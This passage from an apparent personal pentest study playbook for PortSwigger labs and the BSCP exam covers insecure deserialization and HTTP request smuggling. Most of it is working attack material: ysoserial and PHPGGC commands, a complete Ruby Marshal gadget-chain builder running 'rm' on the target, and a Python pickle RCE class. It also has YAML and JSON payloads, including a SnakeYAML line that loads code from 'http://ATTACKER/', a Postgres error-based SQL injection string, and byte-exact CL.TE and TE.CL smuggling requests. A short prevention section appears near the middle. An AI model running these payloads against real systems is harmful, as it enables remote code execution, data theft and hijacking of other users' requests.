> reason a Commons chain "doesn't work".

### Reading Deserialization Errors — the classpath oracle

**Reframe:** on a Java target the error message is not a failure report, it is **free reconnaissance**.
The server is telling you what it has and what it does not. Never discard a stack trace — read it, then narrow.

| Error | What it proves | Next move |
|---|---|---|
| `ClassNotFoundException: org.foo.Bar` | Deserialization **runs**. Library containing `org.foo` is **absent** | Cross off every gadget depending on that library. Pick one whose package differs |
| `NoClassDefFoundError` | Class was found once but failed to initialise, or a transitive dep is missing | Library is partially there — try a sibling gadget on the same lib |
| `InvalidClassException: ... local class incompatible: stream serialVersionUID = X, local = Y` | Library is **present**, wrong **version** | Strongest possible signal. Install that exact version locally and rebuild the payload against it |
| `ClassCastException` | The chain **deserialized fully**; the app just did not like the resulting type afterwards | Often means the payload already **fired** — check for side effects before touching the payload |
| `StreamCorruptedException` / `EOFException` / `OptionalDataException` | **Your encoding is broken**, not the gadget | base64 padding, `+` `/` `=` not URL-encoded, Burp double-encoding, truncated value |
| `java.io.InvalidClassException: filter status: REJECTED` | JEP 290 **allow-list filter** is active | Gadget hunting is over — look for a class already on the allow-list |
| No error, no effect | Filtered upstream, or it worked blind | Re-send `URLDNS` to distinguish |

> **Rule:** `StreamCorruptedException` and friends mean **stop changing gadgets**. The bytes never reached
> the object graph. Fix transport first — a broken payload and a wrong gadget look identical if you don't read the class name.

#### Algorithm — picking the right gadget

```
0. CONFIRM the transport works
   ysoserial URLDNS 'http://ID.oastify.com' | base64 -w0   → paste → DNS hit?
   ├── DNS hit          → deserialization confirmed, encoding correct. Go to 1.
   ├── StreamCorrupted  → encoding problem. Fix base64 / URL-encoding. Do NOT change gadget.
   └── nothing at all   → is this value even deserialized? flip 1 byte → expect an error.
                          No error on a corrupted value = it is not deserialized. Stop.

1. LEARN the classpath — cheapest source first
   a) Any stack trace already returned?  → read the package name in ClassNotFoundException
   b) GadgetProbe (BApp)                 → systematic class enumeration via DNS oracle
   c) Fingerprint the app                → Jenkins/Spring/JBoss imply known dependency sets
   d) Nothing available                  → Jdk7u21 (JDK-only), then brute force by family

2. NARROW the list
   Open `ysoserial -h` and read the Dependencies column.
   Delete every gadget whose library the errors have ruled out.
   Group what remains by library, not by gadget number.

3. TRY one per library, not one per gadget
   Gadgets on the same library mostly differ in the internal path, not the requirement.
   CC1/3/5/6/7 all need commons-collections 3.x → if 3.x is absent, all five are dead. Test ONE.
   CC2/CC4      need commons-collections4 4.0   → separate test.

4. READ the new error and loop back to 2
   The error changed  → progress: you moved deeper into the chain.
   The error is identical → that library is genuinely missing, move to the next family.

5. VERSION mismatch (serialVersionUID) is a WIN, not a failure
   The lib is there. Download that exact version, put it on your local classpath,
   regenerate with ysoserial against it.
```

**Worked example:**
```
payload : CommonsCollections6
error   : ClassNotFoundException: org.apache.commons.collections.keyvalue.TiedMapEntry
read    : package is `...collections`, no digit → commons-collections 3.x is ABSENT
          but deserialization itself RAN → transport and encoding are fine
narrow  : CC1, CC3, CC5, CC6, CC7 all depend on 3.1 → all five dead, do not retry them
remain  : CC2, CC4 (commons-collections4:4.0, package `...collections4`)
action  : ysoserial CommonsCollections4 'CMD' | base64 -w0
```

**PHP — PHPGGC**
```bash
phpggc -l                                    # list chains
phpggc -l Symfony                            # filter
phpggc -i Symfony/RCE4                       # info on one chain
phpggc Symfony/RCE4 exec 'id' | base64 -w0
phpggc -p phar -b -f -o exploit.phar Monolog/RCE1 system 'id'
```
Order to try: `Monolog/RCE*` → `Guzzle/*` (FW = file write) → `Symfony/*` → `Laravel/*` → CMS-specific.

> **Signed cookies.** If the value looks like `<base64>.<hmac>`, gadget hunting is wasted time until the key is found.
> Look in `phpinfo`, `.env`, `/dev/`, framework defaults (Symfony `APP_SECRET`). Solve the signature *first*.

**Ruby — Marshal (documented gadget chain)** — VERIFIED on PortSwigger lab (Ruby 2.7)

Session cookie is a **marshaled Ruby object**: URL-decode → base64-decode → starts with `\x04\x08`. No generator tool like phpggc/ysoserial — you take a **documented universal chain** and change the command. **There are TWO different chains, and the Ruby version decides which one fires:**

| Chain | Sink | Works on | Fails on |
|---|---|---|---|
| **StubSpecification `@loaded_from = "\|cmd"`** (PayloadsAllTheThings, deser-ruby tool) | `Kernel#open("\|cmd")` pipe | Ruby **≤ 2.6** | **2.7+** |
| **vakzz "Universal 2.x-3.x"** (`Net::WriteAdapter → Kernel.system`) | `Kernel.system(cmd)` direct | Ruby **2.0 – 3.0.2** | 3.0.3+ (patched) |

> **Decisive error signature.** If you send the StubSpecification payload and the response shows
> `No such file or directory @ rb_sysopen - |cmd (Errno::ENOENT)` in `stub_specification.rb` —
> the chain **fired** (encoding + transport are correct) but on 2.7+ `#data` uses `File.open`, so `|cmd`
> is opened as a **literal filename**, never executed. This is the sign to switch to the `Kernel.system` chain.
> Most PortSwigger labs are Ruby 2.7 → **use the vakzz chain, not the `|open` one.**

**The `|open` variant (Ruby ≤ 2.6 only)** — self-contained hex blob, swap command in pure Python (no Docker):
```python
python3 -c '
import base64, urllib.parse
h = "0408...FULL_HEX..."                       # PayloadsAllTheThings pack("H*") blob
raw = bytes.fromhex(h)
old = b"\x0d|id 1>&2"                           # length byte (len+5) + original command
cmd = b"|rm /home/carlos/morale.txt"           # leading | is mandatory
raw = raw.replace(old, bytes([len(cmd)+5]) + cmd)   # recompute length byte automatically
print(urllib.parse.quote(base64.b64encode(raw).decode()))
'
```

**The `Kernel.system` variant (Ruby 2.7+ — this is what the lab needs).** Needs Ruby 2.x to *build* it (the gadget classes must exist to `Marshal.dump`), so generate it in Docker matched to the target. Save as `vakzz-chain.rb`:
```ruby
require 'net/http'; require 'base64'
Gem::SpecFetcher; Gem::Installer                         # autoload the classes
module Gem; class Requirement; def marshal_dump; [@requirements]; end; end; end  # don't fire on dump

command = 'rm /home/carlos/morale.txt'                   # <-- or 'curl X.oastify.com' for blind
wa1 = Net::WriteAdapter.new(Kernel, :system)
rs  = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1); rs.instance_variable_set('@git_set', command)
wa2 = Net::WriteAdapter.new(rs, :resolve)
i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0); i.instance_variable_set('@header', 'aaa')
n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i); n.instance_variable_set('@debug_output', wa2)
t = Gem::Package::TarReader.allocate; t.instance_variable_set('@io', n)
r = Gem::Requirement.allocate;        r.instance_variable_set('@requirements', t)
payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.strict_encode64(payload)                     # one line, no wrapping
```
Run it on Ruby matching the target (command goes in `@git_set`):
```bash
# macOS has no Docker Desktop here -> colima provides the daemon
colima start
docker run --rm -v "$PWD":/app -w /app ruby:2.7 ruby vakzz-chain.rb
# take the base64 -> URL-encode -> set as the `session` cookie -> send any request
```
> **Gotchas that cost time:** (1) your host Ruby 3.4+/4.x **cannot build** either chain — `Net::WriteAdapter` is gone and `base64` is not default-gem; always build in `ruby:2.7`. (2) `daemon is running` / `docker.sock no such file` = the daemon is off: `colima start` (not Docker Desktop on this box). (3) use `strict_encode64` (plain `encode64` wraps at 60 chars with `\n` and breaks the cookie). (4) URL-encode the base64 (`+ / =` → `%2B %2F %3D`).
> **Lab:** *Exploiting Ruby deserialization using a documented gadget chain* — solved via the vakzz `Kernel.system` chain in `ruby:2.7`. Unlikely on the BSCP exam (PHP deser dominates) — know the shape, don't over-invest.

### Level 6 — Custom Gadget Chain

Work **backwards, sink → kick-off**.

1. **Find the sink:**
```bash
# PHP
grep -rnE "eval\(|assert\(|system\(|exec\(|passthru\(|call_user_func|file_put_contents|include|unlink" .
# Java
grep -rnE "Runtime.getRuntime|ProcessBuilder|ScriptEngine|Method.invoke|InitialContext.lookup" .
```
2. Find who calls it with an argument sourced from an object field.
3. Climb until you reach an automatically-invoked method (`__destruct`, `__toString`, `__wakeup`, `readObject`).
4. **Find the bridge** — the spot where an object is used as a string (concat, `echo`, `strlen`, comparison). That triggers `__toString()` on any nested object.
5. Build it locally: declare the same class *signatures* (bodies not needed) and call `serialize()`.

```php
<?php
class DefaultMap { public $callback; }
class Product { public $desc; }

$o = new DefaultMap(); $o->callback = "exec";
$p = new Product();    $p->desc = $o;
echo urlencode(base64_encode(serialize($p)));
```

> Java: don't hand-craft bytes. Use `ObjectOutputStream` with the same classes on the classpath.
> `serialVersionUID` must match the server's — a mismatch is printed in the stack trace, which is a free leak.

#### Custom app-class serializer — when ysoserial has no gadget

`readObject` sink reachable but **no library gadget lands** (scanner all "NOT vulnerable" / `ClassNotFoundException`). If the app's own source has a `Serializable` class with a dangerous `readObject`, serialize **that class** yourself with a minimal stub.

```java
// STUB: same package + class name + serialVersionUID + field names/types as server.
// NO custom writeObject (server does defaultReadObject -> you write default).
// NO transient fields, NO server's readObject/logic body.
public class ProductTemplate implements Serializable {
    static final long serialVersionUID = 1L;   // must match or InvalidClassException
    private final String id;                    // field the server reads into its sink
    public ProductTemplate(String id){ this.id = id; }
}
// BUILDER (separate main): new ProductTemplate(PAYLOAD) -> ObjectOutputStream.writeObject
//   -> Base64 -> (= -> %3d). Verify: base64 -d | xxd  => ac ed 00 05 + class name + payload.
//   StreamCorrupted / header `27 20..` (' U..) = you sent the raw string, not a serialized object.
```
Reusable template: `~/BSCP/training/expert/deserialization/java/` (stub + BuildPayload.java). PHP twin: `.../php/`.

**If the gadget's sink is SQLi** (`readObject` concatenates a field into `Statement.executeQuery`) and nothing is displayed -> **error-based via type cast** (Postgres):
```
' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS int)-- -
```
Scalar subquery (1 row, 1 col). No UNION / column-count / visible field needed — value lands in `invalid input syntax for type integer: "<value>"`. No error firing (row filter short-circuits) -> `OR` instead of `AND`.
> This is a **deserialization -> SQLi** chain: deser is only the delivery, SQL is the real sink. Fresh real-world instance: Apache Tomcat session deser **CVE-2025-24813** (partial PUT writes a session file; `JSESSIONID=.x` triggers `FileStore` deserialization).

### PHAR Deserialization — no `unserialize()` required

PHAR archives store metadata **serialized**. Any file operation through the `phar://` stream wrapper deserializes that metadata automatically. So *any* file function with an attacker-controlled path is a deserialization sink.

```php
// all of these trigger it
file_exists("phar://./uploads/avatar.jpg/x")
file_get_contents(), fopen(), is_dir(), filesize(),
getimagesize(), md5_file(), stat(), include()
```

Chain: **upload** (known path) + **file operation with controllable path** → generate PHAR with gadget in metadata → disguise as an allowed type (JPEG magic `\xff\xd8\xff`) → reference via `phar://`.

```bash
phpggc -p phar -b -o exploit.jpg Monolog/RCE1 system 'rm /home/carlos/morale.txt'
# -p phar : pack as PHAR   -b : prepend fake magic bytes   -f : fast-destruct
```

> PHP 8.0+ handles PHAR metadata far more cautiously; 8.4 restricts autoloading during it. Legacy targets remain vulnerable.

### Other Stacks

**Python — pickle** (simplest RCE of all, no chain needed):
```python
import pickle, base64, os
class RCE:
    def __reduce__(self): return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(RCE())).decode())
```
Same risk: `yaml.load()` without SafeLoader, `jsonpickle`, `dill`, `numpy.load(allow_pickle=True)`.

**Ruby** — `Marshal.load`, `YAML.load`, `Oj`, `Ox`. Universal chain: `Gem::SpecFetcher` → `Gem::Installer` → `Kernel#system`, triggered via `hash` on a Hash key.

**.NET**
```
ysoserial.exe -f Json.Net -g ObjectDataProvider -o base64 -c "calc.exe"
ysoserial.exe -p ViewState -g TextFormattingRunProperties --validationalg="SHA1" --validationkey=<KEY> -c "cmd"
```
ViewState: `enableViewStateMac=false` or a known `machineKey` from `web.config` → direct RCE.

**"Safe" formats that aren't:**
```yaml
# SnakeYAML
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/"]]]]
# PyYAML
!!python/object/apply:os.system ["id"]
```
```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```
Also: Jackson `enableDefaultTyping()`, Json.NET `TypeNameHandling`, fastjson `@type`.

### Tooling

| Tool | Purpose |
|---|---|
| **Java Deserialization Scanner** (BApp) | detection + exploitation, ysoserial built in |
| **Freddy** (BApp) | Java/.NET detection incl. JSON/XML libraries |
| **GadgetProbe** (BApp) | DNS oracle — enumerate classes present on the classpath |
| **ysoserial / ysoserial.net** | payload generation (Java / .NET + ViewState) |
| **PHPGGC** | PHP gadget chains and PHAR |
| **SerializationDumper** | readable dump of a Java stream — best learning tool |
| **marshalsec** | chains for Java JSON/YAML libraries |
| **Burp Collaborator** | OOB confirmation (URLDNS, DNS exfil) |

### Prevention

```php
$data = unserialize($input, ['allowed_classes' => false]);       // no objects at all
$data = unserialize($input, ['allowed_classes' => ['MyDto']]);   // allow-list
```
```java
ObjectInputFilter f = ObjectInputFilter.Config.createFilter("com.example.dto.*;java.base/*;!*");
ois.setObjectInputFilter(f);   // JEP 290
```
```python
yaml.safe_load(data)   # never pickle.loads on untrusted input
```
Plus: prefer data formats (JSON/protobuf) with explicit schema and manual DTO mapping; HMAC-sign and verify **before** deserializing; run deserialization at low privilege; alert on deserialization exceptions; keep dependencies patched (most chains are known CVEs).

### Deserialization — Quick Decision Tree

```
Suspicious value (base64 / binary)?
  └── base64 -d → look at the first bytes
        ├── O:N:"..."       → PHP serialize
        ├── rO0AB / \xac\xed → Java
        ├── AAEAAAD/////     → .NET BinaryFormatter
        ├── gASV / \x80\x04  → Python pickle
        ├── BAh              → Ruby Marshal
        ├── {"@class": / !!  → typed JSON / YAML
        └── H4sIA            → gzip — decompress, repeat

Format known:
  ├── 1) Is it SIGNED (<blob>.<hmac>, or a separate mac param)?
  │        YES → find the key first (.env, phpinfo, framework defaults). Nothing else matters until then.
  │
  ├── 2) EASY PATH: does the object hold a logic-controlling field?
  │        isAdmin / role / user_id / price / balance → change the VALUE     (Level 1)
  │        comparison uses ==                        → change the TYPE      (Level 2)
  │
  ├── 3) Is source available (backup, .git, stack trace, /libs/)?
  │        YES → hunt magic methods in app code      (Level 3–4)
  │              found a sink? → build a custom chain (Level 6)
  │        NO  → go to 4
  │
  └── 4) BLIND: confirm deserialization out-of-band FIRST
           Java: ysoserial URLDNS → Collaborator
           PHP : Monolog/RCE1 with curl to Collaborator
           ├── DNS received → deserialization CONFIRMED
           │      Java: GadgetProbe → map classpath → pick the exact gadget
           │      PHP : cycle PHPGGC chains (Monolog → Guzzle → Symfony → Laravel)
           └── No DNS → check:
                  - does the value even parse? (flip 1 byte → expect 500 / behaviour change)
                  - any file function with a controllable path? → PHAR
                  - is it just encrypted data, not serialized at all?
```

> **Rule that saves hours:** do not start hunting gadget chains until deserialization itself is **confirmed**
> by the simplest possible signal (URLDNS, or one flipped byte producing a stack trace). Otherwise you spend
> an evening firing chains at a value that is AES-encrypted and never deserialized at all.


---

# HTTP Request Smuggling

**When to look for it:** any target sitting behind something — CDN (Cloudflare, Akamai, Fastly), reverse proxy (nginx, HAProxy, Apache mod_proxy), load balancer, WAF, API gateway, Kubernetes ingress. Signals: `Via`, `X-Cache`, `CF-Ray`, `X-Served-By`, `Server: AkamaiGHost` headers; different behaviour between `HTTP/1.1` and `HTTP/2`; a `/admin` that returns 403 "blocked by front-end" instead of 404. No proxy in front = no classic smuggling (but see [CL.0](#cl0--the-single-server-variant) — that one needs only one server).

## Core Mental Model — one connection, two opinions about where a request ends

Every other bug in this playbook is about *what* you send. Smuggling is about *where the request ends*.

```
        you  ──TLS──▶  FRONT-END  ──plain HTTP/1.1, REUSED socket──▶  BACK-END
                       (CDN/proxy)                                     (origin)
```

The front-end and the back-end read the same byte stream. If they disagree by even one byte about where request #1 stops, the leftover bytes become the **prefix of the next request on that socket** — and that next request belongs to *somebody else*.

| | FRONT-END says | BACK-END says | Result |
|---|---|---|---|
| CL.TE | body is `Content-Length` bytes | body ends at the chunked terminator | back-end holds the tail as a prefix |
| TE.CL | body ends at the chunked terminator | body is `Content-Length` bytes | back-end swallows part of the *next* request |
| TE.TE | one of them is tricked into ignoring `TE` | the other honours it | collapses into CL.TE or TE.CL |
| CL.0 | forwards `Content-Length` bytes | *ignores the body entirely* | whole body becomes a prefix |
| H2.CL / H2.TE | HTTP/2 frame length | `Content-Length` / `Transfer-Encoding` of the downgraded request | see [HTTP/2](#http2--why-modern-stacks-are-still-vulnerable) |

> **The one sentence to remember:** smuggling is not an injection into a *parameter*, it is an injection into the *connection*. The payload does not affect your own response — it affects the **next** request that lands on that back-end socket.

### The three preconditions

```
1. Front-end and back-end are different software  → different parsers → different opinions
2. The back-end connection is REUSED for multiple clients' requests (keep-alive pooling)
3. You can make the two disagree about body length
```

> Precondition 2 is why your poisoned prefix reaches a victim. If the back-end opens a fresh socket per client request, you can still desync — but you only ever poison *yourself* (that is still enough for [tunnelling](#request-tunnelling) and for bypassing front-end controls).

### Why two length headers exist at all

HTTP/1.1 has two ways to say "the body is this long":

```http
Content-Length: 11          ← count the bytes

Transfer-Encoding: chunked  ← read size-prefixed chunks until a 0-chunk
```

The RFC says: if both are present, **`Transfer-Encoding` wins and `Content-Length` must be ignored**. Real servers disagree about this constantly — some prefer `CL`, some reject the request, some mis-parse a slightly malformed `TE`. That disagreement *is* the vulnerability.

### Chunked encoding in 60 seconds

```http
Content-Length: 11

q=smuggling                 ← 11 bytes, flat
```
```http
Transfer-Encoding: chunked

b                           ← 0xb = 11, hex, NOT decimal
q=smuggling                 ← the chunk data
0                           ← zero-length chunk = "body is over"
                            ← blank line closes the message  (this line is mandatory)
```

> Chunk sizes are **hexadecimal**. `10` means 16 bytes, not 10. Half of all failed TE.CL labs are a decimal chunk size.

---

## Burp Setup — do this before the first payload

This is where most people lose an evening. None of these are optional.

| Setting | Where | Why |
|---|---|---|
| Disable HTTP/2 | Settings → Network → HTTP → uncheck **Default to HTTP/2 when the server supports it** | Classic CL.TE/TE.CL do not exist in HTTP/2. If Repeater speaks h2, your payload is re-encoded into frames and silently sanitised |
| Turn off CL auto-update | Repeater → **⚙ / kebab menu → uncheck "Update Content-Length"** | Burp helpfully "fixes" your deliberately-wrong `Content-Length`. That fix is the bug removal |
| Use `\r\n` line endings | Repeater raw tab does this already | A lone `\n` is parsed differently by nginx vs the origin — it changes the result you are trying to measure |
| Send on one connection | Repeater tab group → **Send group in sequence (single connection)** | Two-request labs need request #2 to hit the socket you just poisoned |
| Keep the trailing blank line | end of the raw editor | `0\r\n\r\n` needs its terminating CRLF. Burp does not add it for you |

```
Repeater right-click → "Change request protocol" → HTTP/1     ← per-request override
Inspector → Request attributes → Protocol                     ← same thing, other route
```

> **For HTTP/2 labs only, invert two of these:** re-enable HTTP/2, and tick Settings → Network → HTTP → **Allow HTTP/2 ALPN override** so Burp will speak h2 even when the front-end pretends not to support it.

> Verify the protocol you actually sent in **Logger** or the Repeater "Request attributes" panel before you conclude "the target is not vulnerable". Being silently upgraded to h2 is the single most common false negative.

---

## Detection — timing first, it is free

Timing probes cause no damage and no cross-user impact. Run them before anything else.

### Which variant am I looking at? — the identification algorithm

You never guess the variant and you never read it off a banner. You **ask the target two mirror-image questions** and see which one makes it hang.

```
0. Setup      : HTTP/1.1 forced, "Update Content-Length" OFF, connection reuse ON
1. Baseline   : send a normal POST. Note the response time. Everything is measured against this.
2. CL.TE probe: hangs?  → CL.TE                      ← run this one FIRST (least disruptive)
3. TE.CL probe: hangs?  → TE.CL
4. Neither?   → you are in TE.TE territory (or it is simply not vulnerable)
                → sweep the obfuscation list, re-running BOTH probes for each
5. Confirm    : differential responses. Never report on timing alone.
```

> **TE.TE is not a third thing you detect.** It is the state where *both* servers honour `Transfer-Encoding`, so they agree and nothing hangs. Your job is to break the tie: an obfuscated `TE` header that exactly one of them fails to parse. The moment you succeed, the target collapses into CL.TE or TE.CL — and you detect it with the same two probes. That is why step 4 loops back to steps 2 and 3.

```
        both honour TE  →  they AGREE  →  no desync
                            │
        obfuscate the TE header so exactly ONE stops seeing it
                            │
            ┌───────────────┴───────────────┐
   front-end blind to TE              back-end blind to TE
   → front-end falls back to CL       → back-end falls back to CL
   → CL.TE                            → TE.CL
```

### The brief often names the variant for you

On labs — and in real recon notes — one sentence decides the wrapper before you send anything.

| Wording | Front-end | Back-end | Variant |
|---|---|---|---|
| "the front-end server doesn't support chunked encoding" | falls back to `CL` | honours `TE` | **CL.TE** |
| "the back-end server doesn't support chunked encoding" | honours `TE` | falls back to `CL` | **TE.CL** |
| "both servers support chunked encoding" | honours `TE` | honours `TE` | **TE.TE** — obfuscate to break the tie |

> Read that line before building the payload. The arithmetic is the same either way, so a correct chunk size on the wrong wrapper still fails — and it fails with a **500**, which reads like a payload bug rather than a variant bug.

```
symptom:  chunk size is arithmetically correct, response is 500
cause:    TE.CL shape on a CL.TE target
          front-end (CL: 4) forwards only "40\r\n"
          back-end (TE) reads a chunk header promising 64 bytes, receives none → 500
```

### Reading the result

| Probe 1 (CL.TE) | Probe 2 (TE.CL) | Conclusion |
|---|---|---|
| **hangs** | — | **CL.TE** — stop probing, go to differential confirmation |
| normal | **hangs** | **TE.CL** |
| normal | normal | no disagreement *yet* → TE.TE sweep, or genuinely not vulnerable |
| both hang | | suspicious — usually a network/proxy timeout, not two desyncs. Re-baseline |
| `400` / `501` immediately | | something in the chain **rejects** chunked → see the diagnostic below |

> **Order matters.** Always run the CL.TE probe first. If the target is actually CL.TE, the TE.CL probe leaves a broken prefix on the socket and can break the site for real users. On an engagement that belongs in your ROE; on a lab it just wastes a reset.

### Probe and exploit are different requests — never blend them

The commonest self-inflicted wound: taking the timing probe, pasting a smuggled request under it, and keeping the probe's `Content-Length`.

| | **Timing probe** | **Exploit** |
|---|---|---|
| Goal | **starve** the back-end so it hangs | **deliver** a request to the back-end |
| Outer `Content-Length` | deliberately **too small** (`4`, `6`) | **honest** — covers the entire body |
| Body | `1` / `A` / `0` — truncated on purpose | `0\r\n\r\n` + the smuggled request |
| Success looks like | a 5–10 s hang | the smuggled request's own response |

```http
POST / HTTP/1.1
Transfer-Encoding: chunked
Content-Length: 4          ← probe value. Leaves the front-end forwarding "1\r\nA" only.
                             Anything you write below this NEVER LEAVES THE FRONT-END.
1
A
0

GET /admin HTTP/1.1        ← discarded. Silently. No error.
```

> **In CL.TE the `Content-Length` is not the lie.** That is TE.CL thinking. In CL.TE the deception is *structural* — the back-end stops at the `0` chunk while the front-end faithfully forwards every byte you declared. So `CL` must be exactly right or the payload never arrives at all.

```
CL.TE exploit :  CL = 5 + len(smuggled)     honest, covers "0\r\n\r\n" + payload
TE.CL exploit :  CL = 4                     the lie; chunk size carries the real length
```

### Free diagnostic — whoever complains is whoever parses

Before the timing probes, one cheap request tells you a lot. Send a **deliberately invalid chunk size**:

```http
POST / HTTP/1.1
Host: vulnerable.net
Transfer-Encoding: chunked

Q
```

| Response                           | What it tells you                                                                    |
| ---------------------------------- | ------------------------------------------------------------------------------------ |
| `400 Bad Request`                  | some server in the chain is genuinely parsing chunked — and errors are attributable  |
| normal `200`                       | nobody parsed the body as chunked → strong hint the front-end is CL-only → **CL.TE** |
| front-end error page (CDN-branded) | the **front-end** parses TE                                                          |
| app-branded error page             | the request reached the **back-end**, so the front-end forwarded it unparsed         |

> Error page *branding* is underused evidence. A Cloudflare 400 and an nginx 400 and a Django 400 look nothing alike, and they tell you exactly how far your request travelled before someone objected.


### CL.TE probe

```http
POST / HTTP/1.1
Host: vulnerable.net
Transfer-Encoding: chunked
Content-Length: 4

1
A
0


```

```
Front-end (CL=4) forwards only "1\r\nA"
Back-end (TE)    waits for a terminating 0-chunk that never arrives  →  TIME-OUT
```

### TE.CL probe

```http
POST / HTTP/1.1
Host: vulnerable.net
Transfer-Encoding: chunked
Content-Length: 6

0


X
```

```
Front-end (TE) stops at the 0-chunk, forwards it
Back-end (CL=6) waits for 6 bytes, got fewer                        →  TIME-OUT
```

> A **delay of several seconds** where the normal response is instant = desync. No delay ≠ not vulnerable (some back-ends have short read timeouts) — fall through to differential responses.

> Run the TE.CL probe **second**. If the target is actually CL.TE, the TE.CL probe leaves a broken prefix on the socket and can break the site for other users. On a live engagement, note the risk in your ROE.

### Confirmation — differential responses

Timing says "something is off". Differential responses prove it and identify the variant.

**The attack request** poisons the socket:

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404nope HTTP/1.1
Foo: x
```

**The normal request** (send immediately after, same connection):

```http
GET / HTTP/1.1
Host: vulnerable.net

```

> If the *second* request returns **404** instead of the home page, the prefix was concatenated onto it. That is confirmed smuggling — and note that the evidence appears in the response to a **different request than the one you attacked with**.

**Rules for a clean confirmation:**

```
1. Both requests must go down the SAME connection (group → send in sequence)
2. Send them quickly — another user's request can win the race and consume your prefix
3. If nothing happens, send the pair 2–3 times; the back-end pool may rotate sockets
4. Use an obviously-wrong path (/404nope). "Different" beats "subtly different"
```

---

## CL.TE — anatomy

Front-end trusts `Content-Length`, back-end trusts `Transfer-Encoding`.

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

```
Front-end reads 6 bytes:  "0\r\n\r\nG"  → forwards all of it
Back-end reads chunked:   "0\r\n\r\n" = end of body
                          → "G" is LEFT OVER, it becomes the start of the next request
Next request "POST / HTTP/1.1..."  becomes  "GPOST / HTTP/1.1..."
```

Send twice → the second response is `Unrecognized method GPOST`. That error message *is* the proof.

> `Content-Length: 6` counts `0` `\r` `\n` `\r` `\n` `G`. Count bytes, not characters you can see. CRLF pairs are two bytes each.

**Lab:** [HTTP request smuggling, basic CL.TE vulnerability](https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te) — Apprentice

## TE.CL — anatomy

Front-end trusts `Transfer-Encoding`, back-end trusts `Content-Length`.

```http
POST / HTTP/1.1
Host: vulnerable.net
Content-Length: 4                ← a lie: only 4 bytes ("5c\r\n") — makes the back-end stop early
Transfer-Encoding: chunked

5c                               ← 0x5c = 92 = THE NUMBER OF BYTES IN THE NEXT REQUEST
GPOST / HTTP/1.1                 ┐
Content-Type: application/x-www-form-urlencoded
Content-Length: 15               │  these 92 bytes are the smuggled request
                                 │
x=1                              ┘
0                                ← terminating chunk (not part of the 92)


```

> **Say it out loud: `5c` is the size of the request that comes next.** Chunked encoding means "here is a number, then that many bytes of data." You are putting a whole HTTP request in as the data, so the number is simply how long that request is — 92 bytes, written in hex as `5c`.

```
Front-end (TE): reads the 0x5c = 92-byte chunk, then the 0-chunk → forwards everything
Back-end (CL=4): reads only "5c\r\n" as the body
                 → the whole 92-byte chunk is LEFT OVER as the next request
```

### Where the two numbers come from

Both numbers in a TE.CL payload look arbitrary and are not. **One is measured, one is a trap.**

**`5c` is measured — it is the number of bytes in the next request.** `5c` hex = `92` decimal, and 92 is the byte length of the smuggled request itself: from the `G` of `GPOST` through the final `1` of `x=1`. Nothing before, nothing after.

```
 18  GPOST / HTTP/1.1                                  ← 16 chars + CRLF
 49  Content-Type: application/x-www-form-urlencoded   ← 47 chars + CRLF
 20  Content-Length: 15                                ← 18 chars + CRLF
  2  <blank line>                                      ← the CRLF that ends the headers
  3  x=1                                               ← body, no trailing CRLF
─────
 92  →  hex(92) = 0x5c
```

Two counting rules decide whether you get this right:

```
1. Every line ending is TWO bytes (\r\n). Burp draws one newline, sends two.
2. The chunk data STOPS at x=1. The CRLF after it is the chunk terminator —
   that belongs to the framing, not to your data. Neither it nor the "0" is counted.
```

**`Content-Length: 4` is the trap** — chosen, not measured. The back-end trusts `CL` and reads only 4 bytes of body: `5` `c` `\r` `\n`. Everything after that is never read as part of this request and stays on the socket as the next request's prefix. That is the desync.

```
5c is what makes the FRONT-END parse correctly
4  is what makes the BACK-END stop early
```

### Why the chunk size must be exact

```
Front-end reads "5c"   → next 92 bytes are chunk data
          reads 92 B   → consumes exactly the smuggled request
          expects CRLF → finds it
          reads "0"    → terminating chunk → message complete → forwards everything
```

| If the size is… | Front-end does | You see |
|---|---|---|
| too small (`50`) | consumes 80 bytes, then reads `h: 15...` as the **next chunk size** | `400 Bad Request` |
| too large (`70`) | eats the `0` terminator as chunk data, waits for bytes that never arrive | hang / timeout |

> There is no tolerance. It is a length prefix — it either matches or the framing collapses.

### Counting the bytes — five methods

**1. Hex tab offset subtraction** — the only method that cannot lie to you about line endings, and it returns the answer already in hex.

```
1. Repeater → request pane → Hex tab
2. The left column is byte offsets, already in HEX
3. Find the first byte of the smuggled request: 47 = 'G' of GPOST   → offset A
4. Find the offset of the byte immediately AFTER its last byte      → offset B
5. Chunk size = B − A
```

> In the Hex tab a CRLF is visible as two cells, `0d 0a`. That is the whole reason this method is trustworthy — you are looking at the wire, not at the rendering.

**2. Let Burp compute it — `Change body encoding`**

```
1. Write the request with the smuggled request as an ordinary body
   (leave "Update Content-Length" ON for this step, so CL is correct)
2. Right-click in the request editor → "Change body encoding"
   → Burp rewrites the body as chunked: correct hex size + 0-terminator, generated for you
3. NOW turn "Update Content-Length" OFF
4. Manually set the outer Content-Length to 4
```

> Burp does the arithmetic, you only sabotage `Content-Length` afterwards. The menu label shifts slightly between Burp versions — it lives in the message-editor right-click menu.

**3. Shell**

```bash
printf 'GPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1' | wc -c
# 92
python3 -c "print(hex(92))"   # 0x5c
```

Reusable helper — paste the smuggled request on stdin, get the hex back:

```bash
chunksize() { python3 -c "
import sys; d=sys.stdin.read().replace('\r\n','\n').replace('\n','\r\n')
print(len(d), '->', format(len(d),'x'))"; }
```

**4. `chunksize.py`** (`/home/kali/htb/swigger/chunksize.py`) — purpose-built: prints the per-line breakdown, the TE.CL chunk size, and the CL.TE outer `Content-Length`, and with `--wrap` emits the whole paste-ready request. See [Tooling I built](#tooling-i-built).

